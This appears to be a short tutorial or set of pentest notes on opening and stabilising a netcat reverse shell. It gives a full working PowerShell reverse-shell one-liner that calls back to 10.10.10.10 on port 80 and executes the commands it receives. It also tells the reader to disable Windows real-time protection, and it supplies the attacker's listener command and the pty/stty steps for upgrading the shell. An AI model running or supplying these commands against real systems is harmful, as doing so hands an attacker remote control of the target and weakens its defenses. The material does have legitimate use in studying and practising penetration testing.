We'll learn ways to stablish a reverse shell using netcat.
Netcat is not stable by default, it is not interactive, has formatting errors and we kill it by using `^C`.

##### For windows:
`$client = New-Object System.Net.Sockets.TCPClient('10.10.10.10',80);$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex ". { $data } 2>&1" | Out-String ); $sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()`
And you need to disable real-time protection on windows

And from the attacker (listener) use rlwrap before the nc
`rlwrap nc -lnvp <port>`
#### Python
Once we have a nc connection, we run this on the primitive reverse shell:
`python -c 'import pty;pty.spawn("/bin/bash")`

Now we have a more decent bash.

In the attacker's machine:
`TERM=xterm`
Stop the process with `^Z` and set:
`stty raw -echo;fg`
This is to configure the `^C, and output stuff`

